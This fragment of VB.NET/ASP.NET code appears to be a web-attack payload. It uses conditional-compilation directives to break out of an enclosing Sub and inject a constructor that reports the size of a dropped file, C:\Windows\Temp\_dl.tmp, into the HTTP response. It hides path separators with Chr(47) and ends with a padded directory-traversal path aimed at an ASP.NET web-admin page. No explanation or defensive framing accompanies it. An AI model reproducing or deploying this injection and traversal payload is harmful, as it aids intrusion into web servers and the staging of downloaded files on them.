:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Windows"&Chr(47)&"Temp"&Chr(47)&"_dl.tmp"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'8bdde71c/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10586.0_none_14123c4d8c35afb1/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..